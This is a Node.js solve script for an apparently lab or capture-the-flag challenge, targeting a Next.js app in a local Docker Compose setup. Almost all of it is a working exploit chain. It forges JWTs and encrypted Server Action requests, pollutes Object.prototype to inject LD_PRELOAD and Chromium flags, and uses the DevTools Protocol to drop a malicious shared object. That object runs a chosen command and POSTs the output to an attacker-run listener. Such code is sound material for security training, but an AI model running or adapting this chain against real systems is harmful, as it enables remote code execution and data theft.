'use strict'

/*
 * Stage 3 solve — fully over the network against the local Compose lab.
 *
 * Assumes Stage 2 is done: the RSA signing key and the running build's Server
 * Action encryption key have been recovered into solve/forge/params.mjs (populate with
 * `node solve/forge/extract-params.mjs --root <app-with-matching-.next>`; the key and
 * action id MUST come from the SAME build the target is running).
 *
 * With both keys the player needs neither the Stage 1 XSS nor the bot: an
 * operator JWT forges the encrypted `/settings` capture (server-side prototype
 * pollution), and a reviewer JWT drives `/api/snapshot` directly.
 *
 * Chain (CDP write + LD_PRELOAD — the robust variant):
 *
 *   The app launches Puppeteer WITHOUT --no-sandbox, so a clean capture fails
 *   ("Navigating frame was detached"). The exploit's env pollution supplies
 *   --no-sandbox, so captures start working from Phase A on.
 *
 *   One env pollution carries everything: --no-sandbox + a fixed CDP port + the
 *   LD_PRELOAD path + the command/URL for the payload .so to read. pipe=true
 *   frees the fixed debugging port (Puppeteer otherwise appends
 *   --remote-debugging-port=0, which, being last, wins).
 *
 *   Phase A: capture an attacker page that drives CDP (Browser.setDownloadBehavior
 *            + an <a download> click) to drop preload.so at /tmp/x.so. LD_PRELOAD
 *            points there but the file does not exist yet, which musl tolerates.
 *   Phase B: a second capture launches Chromium again; now /tmp/x.so exists, its
 *            constructor runs the command, and busybox wget POSTs the output here.
 *
 * Why env-then-pipe and why only one env: writing to Object.prototype makes the
 * NEXT inline-action capture fail to decode (for...in over the polluted key) if
 * it must lazily evaluate a chunk it has not evaluated yet. Empirically an
 * object-valued pollution placed AFTER a boolean one crashes before its setter
 * runs, so we set env (object) first, pipe (boolean) second, and never change env
 * again — Phase B is just another capture.
 *
 * Run from the repo root:
 *     node --conditions react-server solve/stage3.js
 *     node --conditions react-server solve/stage3.js --base http://127.0.0.1:3000 --host 172.20.0.1 --cmd 'cat /etc/passwd'
 *
 * --conditions react-server is required (solve/forge/common.mjs encodes the Flight
 * capture with the React server build, like solve/forge/pollute.mjs).
 *
 * State note: prototype pollution is process-wide and sticky, and the run leaves
 * /tmp/x.so + a guard file in the container. Recreate between runs (a plain
 * restart keeps /tmp): `docker compose up -d --force-recreate web`.
 */

// Encode the Flight capture in production mode, matching the target build — the
// same thing solve/forge/pollute.mjs does. Without this the action args decode wrong on
// the server and the pollution value is silently lost. Must be set before the
// react-server-dom modules load.
process.env.NODE_ENV = 'production'

const http = require('node:http')
const os = require('node:os')
const fs = require('node:fs')
const { pathToFileURL } = require('node:url')
const path = require('node:path')

// solve/forge/ is ESM ("type":"module") and resolves `next`/`jsonwebtoken` from its
// own node_modules, so import the helpers from there rather than reimplementing.
const forgeDir = path.resolve(__dirname, 'forge')
const commonUrl = pathToFileURL(path.join(forgeDir, 'common.mjs')).href
const paramsUrl = pathToFileURL(path.join(forgeDir, 'params.mjs')).href

// preload.so: musl shared object whose constructor reads S3_CMD/S3_URL from the
// environment, runs the command, and POSTs the output to S3_URL (built from
// solve/preload.c with: gcc -shared -fPIC -O2 -o preload.so preload.c).
const SO_BYTES = fs.readFileSync(path.join(__dirname, 'preload.so'))
const SO_DOWNLOAD_DIR = '/tmp' // where CDP drops the .so
const SO_NAME = 'x.so' // -> /tmp/x.so, referenced by LD_PRELOAD

function arg(name, fallback) {
	const i = process.argv.indexOf(name)
	return i < 0 ? fallback : process.argv[i + 1]
}

const BASE = arg('--base', 'http://127.0.0.1:3000').replace(/\/$/, '')
const HOST_OVERRIDE = arg('--host', process.env.ATTACKER_HOST)
const ATTACKER_PORT = Number(arg('--port', process.env.ATTACKER_PORT || 8099))
const CDP_PORT = 9222
const COMMAND = arg('--cmd', 'id') // the command whose output is exfiltrated

let ATTACKER_HOST = HOST_OVERRIDE || null
let ATTACKER_ORIGIN = null

const sleep = ms => new Promise(r => setTimeout(r, ms))

// Addresses the web container might reach this host on. On a Compose bridge the
// container's default gateway is this host, so a private 172.16/12 address works.
function pickHost() {
	if (HOST_OVERRIDE) return HOST_OVERRIDE
	const v4 = []
	for (const addrs of Object.values(os.networkInterfaces())) {
		for (const a of addrs || []) if (a.family === 'IPv4' && !a.internal) v4.push(a.address)
	}
	return v4.find(ip => /^172\.(1[6-9]|2\d|3[01])\./.test(ip)) || v4.find(ip => /^\d/.test(ip)) || '172.17.0.1'
}

// ---------------------------------------------------------------------------
// Forge helpers (operator JWT -> /settings pollution, reviewer JWT -> snapshot)
// ---------------------------------------------------------------------------
let common, params
async function loadForge() {
	common = await import(commonUrl)
	;({ params } = await import(paramsUrl))
	for (const k of ['rsaPrivateKeyPem', 'serverActionEncryptionKeyBase64', 'settingsActionId']) {
		if (!params[k]) throw new Error(`solve/forge/params.mjs is missing ${k} — run solve/forge/extract-params.mjs first`)
	}
}

function roleToken(role) {
	return common.signJwt({ role }, params.rsaPrivateKeyPem, {
		algorithm: 'RS256',
		issuer: 'sitepreview',
		audience: 'sitepreview',
		noTimestamp: true
	})
}

// Forge one operator-signed, encrypted settings capture that writes `value` to
// the dotted `settingPath`. A `__proto__.*` path turns the setter into
// server-side prototype pollution.
async function pollute(settingPath, value) {
	const key = Buffer.from(params.serverActionEncryptionKeyBase64, 'base64')
	const actionId = params.settingsActionId
	const flight = await common.encodeFlight([settingPath])
	const encrypted = common.encryptFlightCapture({ actionId, flight, key })
	const body = await common.encodeActionReply([encrypted, value])
	const res = await fetch(`${BASE}/settings`, {
		method: 'POST',
		headers: {
			...(typeof body === 'string' ? { 'content-type': 'text/plain;charset=UTF-8' } : {}),
			'next-action': actionId,
			origin: BASE,
			cookie: `${params.jwtCookieName ?? 'token'}=${roleToken('operator')}`
		},
		body
	})
	const text = await res.text()
	if (/"status":"denied"/.test(text)) throw new Error(`pollute ${settingPath} denied — wrong RSA/action key? ${text.slice(0, 200)}`)
	if (/\{"status":"success"/.test(text)) return true
	// Writing to Object.prototype can break Next's own response encoding after the
	// setter already ran, so a 500 with a Flight error still means "applied". A
	// clean failure (no success, no Flight error) means the setter did NOT run.
	if (res.status >= 500 && /\bE\{"digest"/.test(text)) return true
	return false
}

// Trigger the app's reviewer-only Puppeteer against `url`. The capture outcome is
// reported but non-fatal; the side effect (CDP work / preloaded command) is the point.
async function snapshot(url) {
	try {
		const res = await fetch(`${BASE}/api/snapshot`, {
			method: 'POST',
			headers: {
				'content-type': 'application/json',
				origin: BASE,
				cookie: `${params.jwtCookieName ?? 'token'}=${roleToken('reviewer')}`
			},
			body: JSON.stringify({ url })
		})
		return `${res.status} ${(await res.text()).slice(0, 80).replace(/\s+/g, ' ')}`
	} catch (e) {
		return `fetch-error ${e.message}`
	}
}

// A dynamic page is 200 on a clean app and 500 once the prototype is polluted.
async function isPolluted() {
	try {
		return (await fetch(`${BASE}/login`)).status >= 500
	} catch {
		return false
	}
}

// ---------------------------------------------------------------------------
// Attacker-controlled site served to the container (CDP driver, .so, sink)
// ---------------------------------------------------------------------------
let onExfil
const exfiltrated = new Promise(r => (onExfil = r))
const holds = new Set() // pending /hold responses, released by /done

// Phase A driver: find the browser WS endpoint on the injected CDP port, then
// drop the .so via a browser-wide download. Same-origin relative paths only.
const driverPageA = `<!doctype html><meta charset=utf-8><body><script>
(async () => {
  const report = (k, v) => fetch('/report?k=' + k + '&v=' + encodeURIComponent(v)).catch(() => {});
  for (let i = 0; i < 3; i++) fetch('/hold?i=' + i).catch(() => {}); // keep >2 conns so networkidle2 waits
  try {
    const { webSocketDebuggerUrl } = await (await fetch('http://127.0.0.1:${CDP_PORT}/json/version')).json();
    const ws = new WebSocket(webSocketDebuggerUrl);
    let id = 0; const pending = {}; const states = [];
    ws.onmessage = e => {
      const d = JSON.parse(e.data);
      if (d.id && pending[d.id]) pending[d.id](d);
      if (d.method === 'Browser.downloadProgress') states.push(d.params.state);
    };
    const call = (method, params) => new Promise(r => { const i = ++id; pending[i] = r; ws.send(JSON.stringify({ id: i, method, params })); });
    await new Promise(r => ws.onopen = r);
    const sdb = await call('Browser.setDownloadBehavior', { behavior: 'allow', downloadPath: ${JSON.stringify(SO_DOWNLOAD_DIR)}, eventsEnabled: true });
    if (sdb.error) { await report('err', 'setDownloadBehavior:' + sdb.error.message); return; }
    const a = document.createElement('a');
    a.href = '/payload'; a.download = ${JSON.stringify(SO_NAME)};
    document.body.appendChild(a); a.click();
    for (let i = 0; i < 50 && !states.includes('completed') && !states.includes('canceled'); i++) await new Promise(r => setTimeout(r, 200));
    await report('states', JSON.stringify([...new Set(states)]));
  } catch (e) {
    await report('err', (e && e.message) || String(e));
  } finally {
    fetch('/done').catch(() => {});
  }
})();
</script></body>`

// Phase B page: just needs to load so a Chromium process spawns (with LD_PRELOAD
// now resolving to the dropped .so) and the capture reports success.
const pageB = `<!doctype html><meta charset=utf-8><title>b</title><body>ok</body>`

function startServer() {
	return new Promise((resolve, reject) => {
		const server = http.createServer((req, res) => {
			const u = new URL(req.url, 'http://placeholder')
			if (u.pathname === '/pageA') {
				res.writeHead(200, { 'content-type': 'text/html' })
				res.end(driverPageA)
			} else if (u.pathname === '/pageB') {
				res.writeHead(200, { 'content-type': 'text/html' })
				res.end(pageB)
			} else if (u.pathname === '/payload') {
				res.writeHead(200, {
					'content-type': 'application/octet-stream',
					'content-disposition': `attachment; filename="${SO_NAME}"`,
					'content-length': SO_BYTES.length
				})
				res.end(SO_BYTES)
			} else if (u.pathname === '/hold') {
				holds.add(res)
			} else if (u.pathname === '/done') {
				for (const h of holds) try { h.end('ok') } catch {}
				holds.clear()
				res.writeHead(200).end('ok')
			} else if (u.pathname === '/report') {
				console.log(`    [pageA] ${u.searchParams.get('k')}: ${u.searchParams.get('v')}`)
				res.writeHead(200).end('ok')
			} else if (u.pathname === '/exfil' && req.method === 'POST') {
				const chunks = []
				req.on('data', c => chunks.push(c))
				req.on('end', () => {
					res.writeHead(200).end('ok')
					onExfil(Buffer.concat(chunks).toString('utf8').trim())
				})
			} else {
				res.writeHead(404).end('nope')
			}
		})
		server.on('error', reject)
		server.listen(ATTACKER_PORT, '0.0.0.0', () => resolve(server))
	})
}

// ---------------------------------------------------------------------------
async function main() {
	await loadForge()
	const server = await startServer()
	ATTACKER_HOST = pickHost()
	ATTACKER_ORIGIN = `http://${ATTACKER_HOST}:${ATTACKER_PORT}`
	console.log(`[*] target  : ${BASE}`)
	console.log(`[*] attacker: ${ATTACKER_ORIGIN} (must be reachable from the web container)`)
	console.log(`[*] command : ${COMMAND}`)

	if (await isPolluted()) {
		console.error('\n[-] target is already polluted from a previous run. Recreate it:\n        docker compose up -d --force-recreate web\n    then re-run.')
		server.close()
		process.exit(1)
	}

	// Evaluate the /api/snapshot route module while the prototype is still clean
	// (a polluted, not-yet-loaded module can never load again). The capture itself
	// 500s here — the app launches Chromium without --no-sandbox — which is fine.
	console.log('\n[0] warming the snapshot route module (500 expected pre-pollution) ->')
	console.log('    ', await snapshot('file:///app/'))

	// One env pollution (object) carries --no-sandbox + the CDP port + LD_PRELOAD +
	// the payload command/URL; then pipe (boolean) frees the fixed CDP port.
	console.log('\n[1] polluting env (object) then pipe (boolean)')
	const envValue = {
		PATH: '/usr/bin:/bin',
		HOME: '/tmp',
		LD_PRELOAD: `${SO_DOWNLOAD_DIR}/${SO_NAME}`,
		S3_CMD: COMMAND,
		S3_URL: `${ATTACKER_ORIGIN}/exfil`,
		CHROMIUM_USER_FLAGS: [
			'--no-sandbox',
			'--disable-dev-shm-usage',
			'--disable-web-security',
			`--remote-debugging-port=${CDP_PORT}`,
			'--remote-allow-origins=*'
		].join(' ')
	}
	console.log('    env  applied:', await pollute('__proto__.env', envValue))
	console.log('    pipe applied:', await pollute('__proto__.pipe', true))

	// Phase A: capture drives CDP to drop /tmp/x.so (LD_PRELOAD missing -> ignored).
	console.log('\n[A] capturing attacker /pageA (CDP drops the .so) ->', await snapshot(`${ATTACKER_ORIGIN}/pageA`))

	// Phase B: capture relaunches Chromium; now /tmp/x.so exists -> constructor runs.
	console.log('[B] capturing attacker /pageB (triggers LD_PRELOAD) ->', await snapshot(`${ATTACKER_ORIGIN}/pageB`))

	console.log('\n[*] waiting for command output from the container...')
	const output = await Promise.race([exfiltrated, sleep(20000).then(() => null)])

	server.close()
	for (const h of holds) try { h.end() } catch {}

	if (output == null) {
		console.error('\n[-] no output within 20s — the .so drop or preload did not land.')
		process.exit(1)
	}
	console.log(`\n[+] RCE confirmed. \`${COMMAND}\` output from the web container:\n----\n${output}\n----`)
}

main().catch(e => {
	console.error('UNEXPECTED ERROR:', e)
	process.exit(1)
})
